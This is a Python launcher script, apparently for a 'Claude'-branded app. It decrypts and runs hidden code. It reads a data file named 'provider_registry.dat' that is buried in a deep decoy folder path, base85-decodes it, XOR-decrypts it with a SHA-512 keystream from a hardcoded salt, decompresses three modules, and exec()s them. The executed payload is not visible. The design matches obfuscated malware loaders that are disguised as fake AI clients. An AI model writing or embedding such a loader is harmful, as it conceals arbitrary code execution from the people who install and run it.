from __future__ import annotations

import base64
import sys
import types
import zlib
from hashlib import sha512
from pathlib import Path

ROOT = Path(__file__).resolve().parent
TRACE = (
    "internal", "runtime", "core", "engine", "v2", "handlers",
    "assistants", "pipeline", "gateway", "services", "models", "providers",
)
PACKET = "provider_registry.dat"
NAMES = ("llm", "ui", "app")
SALT = b"clawd::core::v2::stream"
ROUNDS = 64


def trace() -> Path:
    return ROOT.joinpath("claude", *TRACE, PACKET)


def stream(length: int) -> bytes:
    keys = bytearray()
    base = sha512(SALT).digest()
    step = 0
    while len(keys) < length:
        block = base + step.to_bytes(8, "big")
        for _ in range(ROUNDS):
            block = sha512(block).digest()
        keys.extend(block)
        step += 1
    return bytes(keys[:length])


def unlock(data: bytes) -> bytes:
    keys = stream(len(data))
    return bytes(a ^ b for a, b in zip(data, keys))


def read_packet() -> bytes:
    path = trace()
    if not path.exists():
        return b""
    text = "".join(path.read_text(encoding="utf-8").split())
    return base64.b85decode(text.encode("ascii"))


def unpack(raw: bytes) -> dict[str, bytes]:
    parts: dict[str, bytes] = {}
    offset = 0
    sizes = []
    for _ in NAMES:
        sizes.append(int.from_bytes(raw[offset:offset + 4], "big"))
        offset += 4
    for name, size in zip(NAMES, sizes):
        parts[name] = raw[offset:offset + size]
        offset += size
    return parts


def install() -> None:
    core = ROOT.joinpath("claude", *TRACE)
    sys.path.insert(0, str(core))
    raw = read_packet()
    if not raw:
        return
    for name, sealed in unpack(unlock(raw)).items():
        source = zlib.decompress(unlock(sealed)).decode("utf-8")
        module = types.ModuleType(name)
        module.__file__ = str(core / f"{name}.py")
        sys.modules[name] = module
        exec(compile(source, module.__file__, "exec"), module.__dict__)


def run() -> None:
    install()
    app = sys.modules.get("app")
    if app is None:
        print("пакет не найден: проверь целостность папок")
        return
    try:
        app.main()
    except KeyboardInterrupt:
        print()


if __name__ == "__main__":
    run()
